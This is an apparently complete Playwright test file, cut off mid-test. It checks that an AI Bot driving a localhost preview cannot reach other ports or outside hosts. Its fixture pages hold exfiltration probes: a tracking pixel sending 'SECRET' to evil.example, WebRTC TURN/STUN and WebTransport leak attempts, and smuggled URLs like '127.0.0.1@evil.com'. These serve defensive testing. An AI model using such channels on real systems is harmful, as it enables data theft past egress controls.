import { execFileSync } from 'node:child_process'
import { createSocket, type Socket as UdpSocket } from 'node:dgram'
import { createServer, type Server } from 'node:http'
import { createServer as createTcp, type Server as TcpServer } from 'node:net'
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import type { Page } from '@playwright/test'
import { WebSocketServer } from 'ws'
import { expect, openBotChat, PREVIEW_PROXY, test } from '../fixtures'
import { showChat } from '../stage'

// B3: a Bot (and a coding session) opens a localhost dev server in a Preview tab and drives it. Fixture servers on 127.0.0.1 only; a scripted model; no provider key.
// The e2e loopback seam is OFF for this spec: Bot web tabs refuse 127.0.0.1 exactly as in production, and the preview works anyway.
const SHOTS = '/Users/natejly/Desktop/personal-agent/app/.claude/worktrees/qa-shots/browser-preview-drive'
const MOD = process.platform === 'darwin' ? 'Meta' : 'Control'
const SOFT = /^The owner is using this tab right now, so nothing was done/
test.use({ keys: false, loopback: false })
test.beforeEach(({}, info) => { for (const d of ['status of 404', 'status of 409']) info.annotations.push({ type: 'allow-console-error', description: d }) }) // the coding tab's git header asks for /git, which the fake engine's sessions do not serve

let dev: Server, dev6: Server | undefined, other: Server, port = 0, port6 = 0, otherPort = 0 // dev6: the same app on [::1] (undefined when this machine cannot bind it)
const hits: string[] = [] // every request that reached the "other" localhost service (a port nobody approved)
let tcpIn = 0 // every TCP connection to it, whatever was spoken (a TURN server, a proxy tunnel, a WebSocket handshake)
const udpIn: string[] = [] // every datagram to it (STUN, QUIC)
let proxy: TcpServer, udp: UdpSocket
const proxied: string[] = [] // the first line of every connection that reached the session's proxy (in production nothing listens there)
const LEAK = (n: string) => `leak-${n}-${Math.random().toString(36).slice(2, 8)}.invalid` // a reserved name: it can never resolve
const wss = new WebSocketServer({ noServer: true })
async function listenIn(srv: Server, from: number, host = '127.0.0.1'): Promise<number> {
  for (let p = from; p < 5200; p++) { const ok = await new Promise<boolean>((r) => { srv.once('error', () => r(false)); srv.listen(p, host, () => r(true)) }); if (ok) return p }
  throw new Error('no free fixture port in 5150-5199')
}
/** The pages of the network-layer test: every channel that can carry something off the machine, aimed at the ungranted local port and at a reserved name. Names come in the query. */
function netPage(kind: string, url: string): string {
  const q = new URL(url, 'http://x').searchParams, leak = q.get('leak') ?? 'x.invalid'
  const O = otherPort
  const names = q.get('rtcnames') === '1'
  if (kind === '/dns') return `<!doctype html><title>dns</title><link rel="dns-prefetch" href="//${leak}">`
  return `<!doctype html><title>net</title><link rel="preconnect" href="https://${leak}"><script>
const R = (window.__r = {})
const t = (k, p) => p.then((v) => { R[k] = v }, (e) => { R[k] = 'ERR ' + ((e && e.name) || e) })
const ws = (u) => new Promise((res, rej) => { const w = new WebSocket(u); w.onopen = () => { w.send('hi') }; w.onmessage = (e) => res(e.data); w.onerror = () => rej(new Error('ws')); setTimeout(() => rej(new Error('timeout')), 4000) })
t('selfFetch', fetch('/echo').then((r) => r.text()))
t('selfXhr', new Promise((res, rej) => { const x = new XMLHttpRequest(); x.open('GET', '/echo'); x.onload = () => res(x.responseText); x.onerror = () => rej(new Error('xhr')); x.send() }))
t('selfWs', ws('ws://' + location.host + '/ws'))
t('otherFetch', fetch('http://127.0.0.1:${O}/f'))
t('otherWs', ws('ws://127.0.0.1:${O}/w'))
t('leakFetch', fetch('http://${leak}/x'))
t('leakWs', ws('ws://${leak}/w'))
R.rtc = typeof RTCPeerConnection + '/' + typeof webkitRTCPeerConnection
R.wt = typeof WebTransport
const f = document.createElement('iframe'); document.documentElement.appendChild(f); R.rtcBlankFrame = typeof f.contentWindow.RTCPeerConnection; R.wtBlankFrame = typeof f.contentWindow.WebTransport
const g = document.createElement('iframe'); g.srcdoc = '<script>parent.__r.rtcSrcdocFrame = typeof RTCPeerConnection; parent.__r.wtSrcdocFrame = typeof WebTransport<\\/script>'; document.documentElement.appendChild(g)
// what a page would do where WebRTC and WebTransport exist: an ICE server (TCP TURN, TLS TURN, STUN) and a WebTransport session at the other port and at the reserved name
if (typeof RTCPeerConnection === 'function') for (const u of ['turn:127.0.0.1:${O}?transport=tcp', 'stun:127.0.0.1:${O}'${names ? `, 'turns:${leak}:5349?transport=tcp', 'turn:${leak}:3478?transport=tcp'` : ''}]) { const p = new RTCPeerConnection({ iceServers: [{ urls: u, username: 'u', credential: 'c' }] }); p.createDataChannel('x'); p.createOffer().then((o) => p.setLocalDescription(o)) }
if (typeof WebTransport === 'function') for (const u of ['https://127.0.0.1:${O}/wt', 'https://${leak}/wt']) try { new WebTransport(u).ready.catch(() => {}) } catch (e) {}
</script>`
}
test.beforeAll(async () => {
  other = createServer((req, res) => { hits.push(req.url ?? ''); res.statusCode = 200; res.end('x') })
  other.on('upgrade', (req, sock) => { hits.push('upgrade ' + (req.url ?? '')); sock.destroy() })
  other.on('connection', () => { tcpIn++ })
  otherPort = await listenIn(other, 5150 + Math.floor(Math.random() * 20))
  udp = createSocket('udp4'); udp.on('message', (m, r) => { udpIn.push(`${r.port}:${m.length}`) })
  await new Promise<void>((r) => udp.bind(otherPort, '127.0.0.1', r))
  proxy = createTcp((c) => { c.once('data', (d) => { proxied.push(String(d).split('\r\n')[0]!.slice(0, 120)); c.destroy() }); c.on('error', () => {}) })
  await new Promise<void>((r, j) => { proxy.once('error', j); proxy.listen(Number(PREVIEW_PROXY.split(':')[1]), '127.0.0.1', r) })
  dev = createServer((req, res) => {
    const p = (req.url ?? '/').split('?')[0]!
    if (p === '/redir') { res.statusCode = 302; res.setHeader('location', 'https://example.org/redir'); return void res.end() }
    if (p === '/toapp') { res.statusCode = 302; res.setHeader('location', (globalThis as unknown as { __appUrl: string }).__appUrl + '/'); return void res.end() }
    if (p === '/echo') return void res.end('echo-ok')
    if (p === '/blank') { res.setHeader('content-type', 'text/html'); return void res.end('<!doctype html><title>blank</title>') }
    if (p === '/net' || p === '/probe' || p === '/dns') { res.setHeader('content-type', 'text/html'); return void res.end(netPage(p, req.url ?? '')) }
    res.setHeader('content-type', 'text/html')
    res.end(`<!doctype html><title>Dev app ${p}</title><body style="margin:0;font:18px sans-serif;background:Canvas;color:CanvasText"><h1 style="margin:10px 12px">Dev app ${p}</h1>
<button id="add" style="margin:8px 12px;padding:8px 18px;font-size:18px" onclick="n.textContent=+n.textContent+1">Add</button> <span id="n">0</span><br>
<input id="name" aria-label="Name" style="margin:8px 12px;width:240px;height:30px;font-size:18px"><br>
<a id="ext" style="margin:8px 12px" href="https://example.org/out">External link</a> <a id="redir" href="/redir">Redirecting link</a> <a id="toapp" href="/toapp">App link</a><br>
<button id="loc" style="margin:8px 12px;padding:6px 14px;font-size:16px" onclick="location.href='https://example.org/loc'">Jump</button>
<button id="meta" style="padding:6px 14px;font-size:16px" onclick="document.head.insertAdjacentHTML('beforeend','<meta http-equiv=refresh content=&quot;0;url=https://example.org/meta&quot;>')">Refresh</button>
<button id="pop" style="padding:6px 14px;font-size:16px" onclick="window.open('https://example.org/pop')">Popup</button><br>
<form id="f" action="https://example.org/post" method="post" style="margin:8px 12px"><input name="q" aria-label="Query"> <button type="submit" id="go">Go</button></form>
<img alt="" width="1" height="1" src="https://evil.example/pixel.png?d=SECRET"><img alt="" width="1" height="1" src="http://127.0.0.1:${otherPort}/pixel.png?d=1">
<script>console.error('dev boom');fetch('http://127.0.0.1:${otherPort}/api').catch(()=>{});try{new WebSocket('ws://127.0.0.1:${otherPort}/ws')}catch(e){}</script>`)
  })
  dev.on('upgrade', (req, sock, head) => { if (req.url === '/ws') wss.handleUpgrade(req, sock, head, (w) => w.on('message', (m) => w.send(String(m)))); else sock.destroy() })
  port = await listenIn(dev, 5170 + Math.floor(Math.random() * 20))
  dev6 = createServer(dev.listeners('request')[0] as never); dev6.on('upgrade', dev.listeners('upgrade')[0] as never)
  port6 = await listenIn(dev6, 5120 + Math.floor(Math.random() * 20), '::1').catch(() => 0)
  if (!port6) dev6 = undefined
})
test.afterAll(() => { dev6?.close(); dev.close(); other.close(); proxy.close(); udp.close(); wss.close() })

type Env = { url: string; token: string; fakeScript: string; throwaway: string; app: import('@playwright/test').ElectronApplication }
let before = ''
test.beforeEach(async ({ env }) => { before = readFileSync(env.fakeScript, 'utf8'); (globalThis as unknown as { __appUrl: string }).__appUrl = env.url })
test.afterEach(async ({ env }) => { writeFileSync(env.fakeScript, before) })
const step = (input: Record<string, unknown>, holdMs?: number) => ({ tool: 'boathouse_browser', input, ...(holdMs ? { holdMs } : {}) })
const put = (env: Env, extra: Record<string, unknown>) => writeFileSync(env.fakeScript, JSON.stringify({ ...JSON.parse(before), ...extra }))
const sleep = (ms: number) => new Promise((r) => setTimeout(r, ms))
const call = async (env: Env, method: string, path: string, body?: unknown): Promise<any> => {
  const r = await fetch(env.url + path, { method, headers: { authorization: `Bearer ${env.token}`, 'content-type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) })
  if (!r.ok) throw new Error(`${method} ${path} ${r.status} ${await r.text()}`)
  return r.json()
}
/** The preview webview of this Bot (its own `agentpreview:<id>` session, never the owner's `preview-<id>`), by webContents id. */
const guestOf = (env: Env, botId: string, p = port) => env.app.evaluate(({ webContents, session }, [id, pp]) => webContents.getAllWebContents().find((w) => w.getType() === 'webview' && w.session === session.fromPartition(`agentpreview:${id}`) && w.getURL().includes(`:${pp}/`))?.id ?? null, [botId, p] as const)
const inGuest = <T,>(env: Env, id: number, js: string) => env.app.evaluate(({ webContents }, [i, code]) => webContents.fromId(i as number)!.executeJavaScript(code as string) as Promise<T>, [id, js] as const)
const urlOf = (env: Env, id: number) => env.app.evaluate(({ webContents }, i) => webContents.fromId(i as number)?.getURL() ?? '', id)

async function bot(page: Page, env: Env) {
  const id = (await call(env, 'GET', '/api/agents')).find((b: { name: string }) => b.name === 'Bot 05').id as string
  let auto: ReturnType<typeof setInterval> | undefined
  const approveAll = () => { auto = setInterval(() => { void call(env, 'GET', '/api/approvals').then((l: { approvalId: string; actionHash: string }[]) => l.forEach((ap) => call(env, 'POST', `/api/approvals/${ap.approvalId}/resolve`, { resolution: 'allow-once', actionHash: ap.actionHash }).catch(() => {}))).catch(() => {}) }, 400) }
  approveAll()
  const status = async () => (await call(env, 'GET', '/api/agents')).find((b: { id: string }) => b.id === id).status as string
  const idle = async () => { for (let i = 0; i < 400; i++) { if ((await status()) === 'idle' && i > 3) return; await sleep(400) } throw new Error('the run did not finish') }
  const start = (text: string) => call(env, 'POST', '/api/sendPrompt', { agentId: id, messageId: crypto.randomUUID(), text })
  const outputs = async (): Promise<string[]> => ((await call(env, 'GET', `/api/agents/${id}/transcript?limit=2000`)).entries as { body: { kind: string; name?: string; output?: string } }[]).filter((e) => e.body.kind === 'tool_call' && e.body.name === 'boathouse_browser').map((e) => e.body.output ?? '')
  const run = async (text: string) => { const n = (await outputs()).filter(Boolean).length; await start(text); await idle(); await sleep(1200); return (await outputs()).filter(Boolean).slice(n) }
  const until = async (n: number) => { for (let i = 0; i < 300 && (await outputs()).filter(Boolean).length < n; i++) await sleep(100) }
  const oi = () => page.evaluate(() => (window as unknown as { __oi: number }).__oi)
  return { id, run, start, idle, outputs, until, oi, pause: () => clearInterval(auto), resume: approveAll, stop: () => { clearInterval(auto); void call(env, 'POST', '/api/interrupt', { agentId: id }).catch(() => {}) } }
}
const listen = (page: Page) => page.evaluate(() => { const w = window as unknown as { __oi: number }; w.__oi = 0; window.desktop.botweb!.onOwnerInput(() => { w.__oi++ }) })
const refs = (text: string, names: string[]) => Object.fromEntries(names.map((n) => [n, new RegExp(`\\[(e\\d+)\\] [a-z]+ "${n}"`).exec(text)?.[1]])) as Record<string, string>

/** A real click from the owner: the host window's pointer routed into the webview by Chromium, as a mouse would. */
async function ownerClick(page: Page, env: Env, view: ReturnType<Page['locator']>, guest: number, sel: string) {
  await inGuest(env, guest, 'scrollTo(0,0)')
  const r = JSON.parse(await inGuest<string>(env, guest, `JSON.stringify(document.querySelector(${JSON.stringify(sel)}).getBoundingClientRect())`)) as { x: number; y: number; width: number; height: number }
  const b = (await view.boundingBox())!
  const z = await env.app.evaluate(({ webContents }, i) => webContents.fromId(i as number)!.getZoomFactor(), guest)
  const x = b.x + (r.x + r.width / 2) * z, y = b.y + (r.y + r.height / 2) * z
  await page.mouse.move(x, y); await page.mouse.click(x, y)
}

test('a Bot asks to open a dev server (a card), drives it in a Preview tab the owner sees, and everything leaving localhost is cancelled', async ({ page, env, theme, size: vp }) => {
  test.setTimeout(900_000)
  mkdirSync(SHOTS, { recursive: true })
  const shot = (n: string) => page.screenshot({ path: `${SHOTS}/${vp.width > 1000 ? 'large' : 'small'}-${n}-${theme}.png` })
  const b = await bot(page, env)
  hits.length = 0
  try {
    // The default browser must never open: every shell.openExternal in main is recorded instead.
    await env.app.evaluate(({ shell }) => { (globalThis as unknown as { __ext: string[] }).__ext = []; (shell as { openExternal: unknown }).openExternal = async (u: string) => { (globalThis as unknown as { __ext: string[] }).__ext.push(u) } })
    const external = () => env.app.evaluate(() => (globalThis as unknown as { __ext: string[] }).__ext)
    put(env, {
      'pv-open': { match: 'pv open', steps: [step({ action: 'preview_open', url: `http://127.0.0.1:${port}/` }), step({ action: 'read_page' })] },
      'pv-refuse': { match: 'pv refuse', steps: [step({ action: 'preview_open', url: 'https://example.com/' }), step({ action: 'preview_open', url: 'http://127.0.0.1@evil.com/' }), step({ action: 'preview_open', url: 'http://localhost.evil.com:3000/' }), step({ action: 'preview_open', port: Number(new URL(env.url).port) }), step({ action: 'navigate', url: `http://127.0.0.1:${port}/` }), step({ action: 'tab_new', url: `http://127.0.0.1:${port}/` }), step({ action: 'tab_new' }), step({ action: 'evaluate', expression: '1+1' })] },
    })
    await page.reload(); await page.locator('.rail').waitFor()
    await listen(page)
    await page.locator(`.rail [data-id="${b.id}"]`).first().click()
    await expect(page.getByRole('textbox', { name: 'Message' })).toBeVisible()
    await page.keyboard.press(`${MOD}+i`)

    // a. Refusals first: nothing opens, no card (the loopback seam is off, so a Bot web tab refuses 127.0.0.1 as in production).
    const refused = await b.run('pv refuse')
    expect(refused[0], 'a public URL').toMatch(/Preview only opens servers on this Mac/)
    expect(refused[1], '127.0.0.1@evil.com').toMatch(/Preview only opens servers on this Mac/)
    expect(refused[2], 'localhost.evil.com').toMatch(/Preview only opens servers on this Mac/)
    expect(refused[3], "Boathouse's own port").toMatch(/Boathouse itself/)
    expect(refused[4], 'navigate to loopback from a Bot web tab is still refused').toMatch(/private, local or a cloud-metadata/)
    expect(refused[5], 'tab_new to loopback is still refused').toMatch(/private, local or a cloud-metadata/)
    expect(refused[7], 'evaluate on a Bot web tab').toMatch(/only on a preview tab/)
    expect(await guestOf(env, b.id), 'no preview was opened').toBeNull()
    expect(await call(env, 'GET', '/api/approvals'), 'refusals raised no card').toHaveLength(0)

    // b. The card: a port is new reach, so the first open asks.
    b.pause()
    await showChat(page) // at 900px the chat and the Stage take turns
    await b.start('pv open')
    const card = page.locator('.approval.pending').first()
    await expect(card).toBeVisible({ timeout: 30_000 })
    await expect(card).toContainText(`Let Bot 05 open 127.0.0.1:${port}?`)
    await card.evaluate((el) => Promise.all(el.getAnimations().map((a) => a.finished)))
    await shot('port-card')
    expect(await guestOf(env, b.id), 'nothing opened before the owner answered').toBeNull()
    b.resume()
    await b.idle(); await sleep(1500)
    const opened = (await b.outputs()).filter(Boolean).slice(-2)
    expect(opened[0], 'preview_open returned the tab and the page').toMatch(/^tabId t\d+\nDev app \//)
    const guest = (await guestOf(env, b.id))!
    expect(guest, 'the preview is a webview in the Bot\'s agentpreview:<id> session').toBeTruthy()
    if ((await page.locator('.chat-stage[data-narrow]').count()) > 0 && (await page.locator('.cs-chat').isVisible())) await page.keyboard.press(`${MOD}+i`) // narrow: the Stage takes the window back
    const tab = page.locator('.bs-tab[data-kind="botweb"]').filter({ hasText: 'Dev app' }) // the refusals above left a blank web tab of its own
    await expect(tab).toHaveCount(1, { timeout: 20_000 })
    await tab.locator('.bs-body').click()
    const view = page.locator('.bw-view[partition^="agentpreview:"]')
    await expect(view).toBeVisible()
    await shot('preview-open')

    // c. Drive it: click, type, screenshot, console, evaluate. None of the Bot's own input reads as the owner's.
    const r = refs(opened[1]!, ['Add', 'Name', 'External link', 'Redirecting link', 'App link', 'Jump', 'Refresh', 'Popup', 'Go'])
    expect(Object.values(r).every(Boolean), `read_page listed the controls: ${opened[1]}`).toBe(true)
    // A grant is for one run: each new run opens the preview again (it asks again; the helper approves), which re-points the same tab.
    const read = step({ action: 'read_page' }), snap = '$snapshotId', open = step({ action: 'preview_open', url: `http://127.0.0.1:${port}/` })
    put(env, { 'pv-drive': { match: 'pv drive', steps: [open, read, step({ action: 'click', ref: r['Add'], snapshotId: snap }), read, step({ action: 'type', ref: r['Name'], snapshotId: snap, text: 'hello' }), step({ action: 'screenshot' }), step({ action: 'console' }), step({ action: 'evaluate', expression: 'document.getElementById("n").textContent + "/" + document.getElementById("name").value' }), step({ action: 'status' })] } })
    const driven = await b.run('pv drive')
    expect(driven.filter((o) => /owner is using/.test(o))).toEqual([])
    expect(await inGuest<string>(env, guest, 'document.getElementById("n").textContent'), 'the Bot\'s click landed').toBe('1')
    expect(await inGuest<string>(env, guest, 'document.getElementById("name").value'), 'the Bot\'s typing landed').toBe('hello')
    expect(driven[5]).toBe('Screenshot attached.')
    expect(driven[6], 'the page\'s own console error').toContain('dev boom')
    expect(driven[6], 'a request to a public host was cancelled and says why').toMatch(/evil\.example\/pixel\.png failed: blocked: a preview opened by a Bot only reaches the localhost ports the owner approved/)
    expect(driven[6], 'a request to another localhost port was cancelled too').toMatch(new RegExp(`127\\.0\\.0\\.1:${otherPort}/(pixel\\.png|api) failed: blocked`))
    expect(driven[6]).not.toContain('SECRET') // the query string never reaches the list
    expect(driven[7]).toMatch(/^Script result \(page output, data\):\n1\/hello$/)
    expect(driven[8]).toContain(`url: http://127.0.0.1:${port}/`)
    expect(await b.oi(), 'no Bot click, key or script registered as owner input').toBe(0)
    expect(hits, 'the ungranted localhost port never saw a request (image, fetch or WebSocket)').toEqual([])

    // d. Leaving localhost is cancelled: a link, a redirect, a location change, a meta refresh, a popup and a form post. The default browser never opens; the page stays.
    const clicks = ['External link', 'Redirecting link', 'App link', 'Jump', 'Refresh', 'Popup', 'Go'] as const
    put(env, { 'pv-leave': { match: 'pv leave', steps: [open, ...clicks.flatMap((n) => [read, step({ action: 'click', ref: r[n], snapshotId: snap })])] } })
    const left = await b.run('pv leave')
    expect(left.filter((o) => /^Done: Click/.test(o)), `every click ran: ${JSON.stringify(left)}`).toHaveLength(clicks.length)
    await sleep(1500)
    expect(await external(), 'the owner\'s default browser was never opened').toEqual([])
    expect(await urlOf(env, guest), 'the page is still on its dev server').toMatch(new RegExp(`^http://127\\.0\\.0\\.1:${port}/`))
    expect(await env.app.evaluate(({ webContents }) => webContents.getAllWebContents().filter((w) => w.getType() === 'webview').map((w) => w.getURL()).filter((u) => /example\.org|example\.com|evil/.test(u))), 'no webview anywhere went to a public page').toEqual([])
    expect(hits).toEqual([])
    // the Boathouse server was never reached through the redirect (the page URL would have moved)
    expect(await urlOf(env, guest)).not.toContain(new URL(env.url).port)

    // e. Owner input on the preview pauses the Bot (soft hold); the Bot's own clicks never counted as the owner's.
    await sleep(4500)
    expect(await b.oi()).toBe(0)
    put(env, { 'pv-soft': { match: 'pv soft', steps: [open, read, step({ action: 'scroll', direction: 'down' }, 2500), step({ action: 'get_text' })] } })
    const n0 = (await b.outputs()).filter(Boolean).length
    await b.start('pv soft')
    await b.until(n0 + 2) // the open and the read
    await ownerClick(page, env, view, guest, '#add')
    await expect.poll(() => b.oi(), { timeout: 5000 }).toBe(1)
    await expect(page.locator('.bt-ctl')).toContainText("You're driving. Bot 05 is paused.", { timeout: 8000 })
    await shot('you-are-driving')
    await b.until(n0 + 4)
    const soft = (await b.outputs()).filter(Boolean).slice(n0)
    expect(soft[2], 'the Bot\'s scroll inside the hold').toMatch(SOFT)
    expect(soft[3], 'a read during the hold works').toContain('Dev app')
    expect(Number(await inGuest<string>(env, guest, 'document.getElementById("n").textContent')), 'only the owner\'s click counted (the page was re-opened at 0)').toBe(1)
    await b.idle()

    // f. The Bot driving: the mark and the act ring are drawn over the preview.
    put(env, { 'pv-ring': { match: 'pv ring', steps: [open, read, step({ action: 'click', ref: r['Add'], snapshotId: snap }, 600), read, step({ action: 'click', ref: r['Add'], snapshotId: snap }, 600), read, step({ action: 'click', ref: r['Add'], snapshotId: snap }, 3000)] } })
    await sleep(4500)
    await b.start('pv ring')
    await expect(page.getByTestId('act-ring').or(page.getByTestId('act-caption')).first()).toBeVisible({ timeout: 30_000 })
    await shot('bot-driving-preview')
    await b.idle()
  } finally { b.stop() }
})

test('a coding session opens a preview with one card and drives it; its tab belongs to that session', async ({ page, env, theme, size: vp }) => {
  test.setTimeout(480_000)
  mkdirSync(SHOTS, { recursive: true })
  const shot = (n: string) => page.screenshot({ path: `${SHOTS}/${vp.width > 1000 ? 'large' : 'small'}-${n}-${theme}.png` })
  const d = mkdtempSync(join(tmpdir(), 'cc-pv-')), repo = join(d, 'pv-repo')
  execFileSync('mkdir', [repo])
  for (const a of [['init', '-q'], ['config', 'user.email', 't@t'], ['config', 'user.name', 't'], ['commit', '--allow-empty', '-qm', 'i']]) execFileSync('git', a, { cwd: repo })
  await call(env, 'POST', '/api/claude-code/repos', { path: repo })
  await call(env, 'PATCH', `/api/agents/${env.throwaway}`, { autonomy: 'careful', skipPermissions: false, autoMode: false })
  writeFileSync(env.fakeScript, JSON.stringify({ go: { match: 'zz-pv', tool: 'code', input: { action: 'start', repo: 'pv-repo', prompt: 'Look at my dev server', title: 'Preview check', worktree: 'none' } } }))
  await openBotChat(page, 'Throwaway')
  await showChat(page)
  const box = page.locator('.composer textarea')
  await box.fill('zz-pv'); await box.press('Enter')
  const approveChat = async () => { const b = page.locator('.approval.pending').getByRole('button', { name: /^Approve/ }).first(); if (await b.isVisible().catch(() => false)) await b.click({ timeout: 5000 }) }
  const sessions = (): Promise<any[]> => call(env, 'GET', '/api/claude-code/sessions')
  await expect.poll(async () => { await approveChat(); return (await sessions()).some((s) => s.title === 'Preview check') }, { timeout: 30_000 }).toBe(true)
  const s = (await sessions()).find((x) => x.title === 'Preview check')
  const tab = page.getByTestId('code-session')
  await expect(tab).toBeVisible({ timeout: 20_000 })
  await expect(tab.locator('.ct-scroll')).toContainText('Fake session: nothing ran.')
  const msg = tab.getByLabel('Message to the session')
  await msg.fill(`preview ${port}`)
  await msg.press('ControlOrMeta+Enter')
  // One card, in the session's tab (the chat card is folded into it), naming the port.
  const ask = tab.locator('.approval.pending')
  await expect(ask).toBeVisible({ timeout: 30_000 })
  await expect(ask).toContainText(`127.0.0.1:${port}`.replace('127.0.0.1', 'localhost'))
  await expect(page.locator('.approval.pending')).toHaveCount(1)
  expect((await call(env, 'GET', '/api/approvals')).length).toBe(1)
  await ask.evaluate((el) => Promise.all(el.getAnimations().map((a) => a.finished)))
  await shot('session-port-card')
  await ask.getByRole('button', { name: /^Approve/ }).click()
  const said = async (): Promise<string> => JSON.stringify(await call(env, 'GET', `/api/claude-code/sessions/${s.id}/events`))
  // The page text reached the session (tainted): its next ACT on the preview asks, as on a site that is not allowed.
  const clickCard = page.locator('.approval.pending').filter({ hasText: /click/i }).first()
  await expect(clickCard).toBeVisible({ timeout: 30_000 })
  await shot('session-click-card')
  await clickCard.getByRole('button', { name: /^Approve/ }).click()
  await expect.poll(said, { timeout: 60_000 }).toContain('Fake preview click:')
  const t = await said()
  expect(t).toMatch(/Fake preview: tabId t\d+/)
  expect(t).toMatch(/Fake preview click: Done: Click/)
  expect(t).not.toContain('Fake browse failed')
  expect((await call(env, 'GET', '/api/approvals')).length, 'no card is left open after the click').toBe(0)
  const guest = await expect.poll(() => guestOf(env, env.throwaway), { timeout: 20_000 }).not.toBeNull().then(() => guestOf(env, env.throwaway))
  expect(await inGuest<string>(env, guest!, 'document.getElementById("n").textContent'), "the session's click landed").toBe('1')
  await shot('session-preview-open')
  await call(env, 'POST', `/api/claude-code/sessions/${s.id}/stop`, {})
  await expect.poll(async () => ((await call(env, 'GET', `/api/claude-code/sessions/${s.id}`)).state), { timeout: 20_000 }).not.toBe('running')
})

test('network layer: an agent-driven preview reaches no other local service and no outside name, on a dead proxy that bypasses only the approved address; evaluate is capped in the page', async ({ page, env }) => {
  test.setTimeout(600_000)
  const b = await bot(page, env)
  const netlog = join(mkdtempSync(join(tmpdir(), 'pv-netlog-')), 'net.json')
  const stderr: string[] = []
  env.app.process().stderr?.on('data', (d: Buffer) => stderr.push(String(d)))
  const leaks = { web: LEAK('web'), probe: LEAK('probe'), dns: LEAK('dns') }
  const resolveProxy = (u: string, prefix = 'agentpreview:'): Promise<string> => env.app.evaluate(({ session }, [id, url, prefix]) => session.fromPartition(`${prefix}${id}`).resolveProxy(url as string), [b.id, u, prefix] as const)
  /** The same session as the agent's preview, but a plain window: no webview guard, no WebRTC removal, only the session's own rules (webRequest and the proxy). Where the network layer alone is on show. */
  const probe = (url: string, ms: number) => env.app.evaluate(async ({ BrowserWindow, session }, [id, u, wait]) => {
    const w = new BrowserWindow({ show: false, webPreferences: { session: session.fromPartition(`agentpreview:${id}`), sandbox: true, contextIsolation: true } })
    w.webContents.setWebRTCIPHandlingPolicy('disable_non_proxied_udp')
    await w.loadURL(u as string).catch(() => {})
    await new Promise((r) => setTimeout(r, wait as number))
    const title = w.webContents.getTitle()
    w.destroy()
    return title
  }, [b.id, url, ms] as const)
  hits.length = 0; tcpIn = 0; udpIn.length = 0; proxied.length = 0
  try {
    await env.app.evaluate(({ netLog }, f) => netLog.startLogging(f as string, { captureMode: 'default' }), netlog)
    const base = `http://127.0.0.1:${port}`
    const open = (path: string) => step({ action: 'preview_open', url: `${base}${path}` })
    put(env, { 'pv-net': { match: 'pv net', steps: [open(`/net?leak=${leaks.web}`)] }, 'pv-cap': { match: 'pv cap', steps: [open('/blank'), step({ action: 'evaluate', expression: "'x'.repeat(4e7)" }), step({ action: 'evaluate', expression: "localStorage.setItem('k', 'stashed-while-driven'); localStorage.getItem('k')" })] } })
    await page.reload(); await page.locator('.rail').waitFor()
    await page.locator(`.rail [data-id="${b.id}"]`).first().click()
    await expect(page.getByRole('textbox', { name: 'Message' })).toBeVisible()
    await page.keyboard.press(`${MOD}+i`)
    await showChat(page)

    // 1. The page runs every channel; the fixture's own server (the approved address) works, nothing else answers.
    await b.run('pv net')
    const guest = (await guestOf(env, b.id))!
    expect(guest).toBeTruthy()
    await sleep(7000)
    const r = JSON.parse(await inGuest<string>(env, guest, 'JSON.stringify(window.__r)')) as Record<string, string>
    expect(r['selfFetch'], 'the approved dev server still serves a same-origin fetch').toBe('echo-ok')
    expect(r['selfXhr']).toBe('echo-ok')
    expect(r['selfWs'], 'and its WebSocket').toBe('hi')
    for (const k of ['otherFetch', 'otherWs', 'leakFetch', 'leakWs']) expect(r[k], k).toMatch(/^ERR/)
    test.info().annotations.push({ type: 'apis-in-the-preview', description: `RTCPeerConnection ${r['rtc']}, WebTransport ${r['wt']}` })
    expect(await guestOf(env, b.id), 'the preview is still the one webview').toBe(guest)
    expect({ tcpIn, udpIn, hits }, 'the second local listener saw nothing from the page').toEqual({ tcpIn: 0, udpIn: [], hits: [] })
    expect(await resolveProxy('https://example.com/'), 'any outside address goes to the dead proxy').toBe(`PROXY ${PREVIEW_PROXY}`)
    expect(await resolveProxy(`http://127.0.0.1:${otherPort}/`), 'so does another local port').toBe(`PROXY ${PREVIEW_PROXY}`)
    expect(await resolveProxy(`http://localhost:${port}/`), 'and the same port under another spelling').toBe(`PROXY ${PREVIEW_PROXY}`)
    expect(await resolveProxy(`${base}/`), 'only the approved host:port is direct (loopback is not bypassed by default)').toBe('DIRECT')
    const fromPage = [...proxied]
    test.info().annotations.push({ type: 'proxy-lines-from-the-preview', description: JSON.stringify(fromPage) })
    expect(fromPage.filter((l) => l.includes(leaks.web)), 'no request for the reserved name reached even the proxy').toEqual([])
    expect(fromPage.some((l) => l.includes(`127.0.0.1:${otherPort}`)), `the page's TURN-over-TCP attempt at the other port was sent to the proxy, not to the port: ${JSON.stringify(fromPage)}`).toBe(true)

    // 2. The network layer alone (a plain window in the same session: no webRequest cancel for RTC, WebTransport and name hints, they never pass it).
    proxied.length = 0
    await probe(`${base}/probe?rtcnames=1&leak=${leaks.probe}`, 7000)
    expect({ tcpIn, udpIn, hits }, 'WebRTC (TURN over TCP, STUN), WebTransport and a preconnect at the other port reached nothing there').toEqual({ tcpIn: 0, udpIn: [], hits: [] })
    test.info().annotations.push({ type: 'proxy-lines-from-the-probe-window', description: JSON.stringify(proxied) })
    expect(proxied.some((l) => l.includes(`127.0.0.1:${otherPort}`)), `the TURN-over-TCP attempt at the other port went to the proxy instead: ${JSON.stringify(proxied)}`).toBe(true)
    proxied.length = 0
    await probe(`${base}/dns?leak=${leaks.dns}`, 4000)
    expect(proxied, 'a dns-prefetch link is not a proxy request').toEqual([])

    // 3. evaluate answers from the page with at most ~9000 chars; evaluate sees its own storage.
    const cap = await b.run('pv cap')
    const big = cap.find((o) => /^Script result/.test(o) && o.includes('xxxx'))!
    expect(big, JSON.stringify(cap).slice(0, 300)).toBeTruthy()
    expect(big.length, 'the 40 MB string was cut in the page').toBeLessThan(9300)
    expect(cap.find((o) => o.includes('stashed-while-driven')), 'the page can use its own storage').toBeTruthy()

    // 4. The last agent tab closes: the partition stays strict on the dead proxy (it is the agent's own, nothing to hand back); the owner's Preview partition is another session and never was on it.
    put(env, { 'pv-close': { match: 'pv close', steps: [step({ action: 'tab_close', tabId: `t${guest}` })] } })
    await b.run('pv close')
    await sleep(1500)
    expect(await guestOf(env, b.id), 'the preview is closed').toBeNull()
